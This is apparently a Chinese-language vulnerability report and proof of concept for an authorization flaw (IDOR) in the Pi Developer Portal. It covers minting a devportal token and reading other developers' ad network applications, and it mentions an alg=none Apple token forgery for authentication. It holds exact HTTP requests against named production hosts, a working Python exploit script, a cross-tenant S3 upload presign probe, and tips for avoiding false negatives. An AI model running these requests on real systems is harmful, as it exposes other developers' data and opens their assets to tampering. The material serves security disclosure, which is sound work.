# Pi Developer Portal 跨开发者读取他人应用广告网络申请表（IDOR）

入口：`GET https://socialchain.app/portal/third_party_apps/{app_id}/ads_network_applications/latest`

## 1. 前置条件（链条）

| # | 需要什么 | 怎么拿 |
|---|---|---|
| A | 任意 Pi `full_access` Bearer | `POST https://api.minepi.com/api/users/apple`，header `w: 2`，body 为 alg=none 自签 Apple identity token（同目标另有条目）；或真实注册开发者账号 |
| B | devportal app-scoped access_token | 用 A 调 `POST https://api.minepi.com/api/apps/consent_sharing` |
| C | 一个不属于自己的 `app_id`（24 位 hex） | 公开元数据接口（如 `/api/apps/fetch_browser_widget_app_info`）app_slug → app_id |

## 2. 步骤与判据

### Step 1 —— 铸造 devportal 令牌

```
POST https://api.minepi.com/api/apps/consent_sharing
Authorization: Bearer <full_access>
Content-Type: application/json
w: 2

{"app_slug":"devportal","scopes":["username"]}
```

返回：

```json
{"oauth":{"access_token":"<REDACTED>","token_type":"Bearer","scope":"username platform"},"app":{...}}
```

复验：`GET https://api.minepi.com/v2/me` → 200，`app_id` 为 devportal 的应用 id（本环境 `60ccc806af21267dac0a491c`）。

### Step 2 —— 越权读（核心）

```
GET https://socialchain.app/portal/third_party_apps/640faf736e505c04ae773b7b/ads_network_applications/latest
Authorization: Bearer <devportal_token>
Accept: application/json
```

返回 200：

```json
{
  "_id": "67210fc3d095edf0f5904c7e",
  "id": "67210fc3d095edf0f5904c7e",
  "third_party_app_id": "640faf736e505c04ae773b7b",
  "user_id": 33,
  "status": "approved",
  "ad_types": {"interstitial": true, "rewarded": true, "banner": false},
  "average_monthly_users_estimate": 6000,
  "additional_notes": "<REDACTED>",
  "submission_terms_accepted": true,
  "created_at": "2024-10-29T15:39:38.779Z",
  "approved_at": "2024-10-29T16:40:18.779+00:00"
}
```

该 app 与当前账号无任何关联，仍然返回全字段 → 缺失归属校验。

### Step 3 —— 三组对照（缺一不可）

| 变体 | 期望 | 含义 |
|---|---|---|
| 同一 URL，`full_access` 令牌 | `403` 空体 | 门户有 post-auth 授权门，200 不是全局无鉴权 |
| 无令牌 / 垃圾令牌 | `401` 空体 | 路由确实需要认证 |
| 同一 `app_id` 的兄弟子路由：`/third_party_apps/<app_id>`、`/wallets/receiving`、`/subscription_services?page=1`、`/ads_network_revenue`、`/check_existing_domain` | 全部 `404 {"type":"app_not_found","message":"No pi app found for id <app_id>"}` | 排除「该 app 对所有路由开放」，定位到本路由单独缺校验 |

第二攻击者复验：用另一个自建账号（uid `2342991115`）铸造的 devportal 令牌读同一 URL → 200 完全相同记录，证明与属主身份无关。

### Step 4 —— 参考实现（python requests）

```python
import requests

API = "https://api.minepi.com"
PORTAL = "https://socialchain.app"

def mint_devportal_token(full_access):
    r = requests.post(
        f"{API}/api/apps/consent_sharing",
        headers={"Authorization": f"Bearer {full_access}",
                 "Content-Type": "application/json",
                 "w": "2"},
        json={"app_slug": "devportal", "scopes": ["username"]},
        timeout=30,
    )
    r.raise_for_status()
    return r.json()["oauth"]["access_token"]

def read_foreign_ads_application(devportal_token, foreign_app_id):
    r = requests.get(
        f"{PORTAL}/portal/third_party_apps/{foreign_app_id}/ads_network_applications/latest",
        headers={"Authorization": f"Bearer {devportal_token}",
                 "Accept": "application/json"},
        timeout=30,
    )
    print(r.status_code, r.text[:500])
    return r
```

## 3. 副产品：跨租户写策略（潜在，未实际使用）

```
GET https://socialchain.app/portal/third_party_apps/640faf736e505c04ae773b7b/app_logo/presign?filename=probe.png&type=image/png
Authorization: Bearer <devportal_token>
```

→ 200，返回 S3 POST 策略：

```json
{"fields":{
  "key":"cache/thirdpartyapp/640faf736e505c04ae773b7b/remote_app_logo/probe.png",
  "acl":"public-read",
  "Content-Type":"image/png",
  "policy":"<REDACTED>"}}
```

key 前缀落在他人 app 的资产目录下，说明写入侧同样缺归属校验；本次未上传，按「潜在」报告。

## 4. 常见失败原因

- 用 `full_access` 令牌直打门户 → 403：令牌类型不对，必须先铸 devportal app-scoped 令牌。
- 只测一个 app_id / 一个账号：应至少两个他人 app_id + 两个自建账号。
- 把兄弟路由的 404 误读成「漏洞不可用」：404 是其它路由归属校验生效的证据。
- 令牌过期：铸造后尽快使用，跨天需重铸。
- 代理返回统一错误页造成假阴性：直连与域前置各留一份原始报文对照。
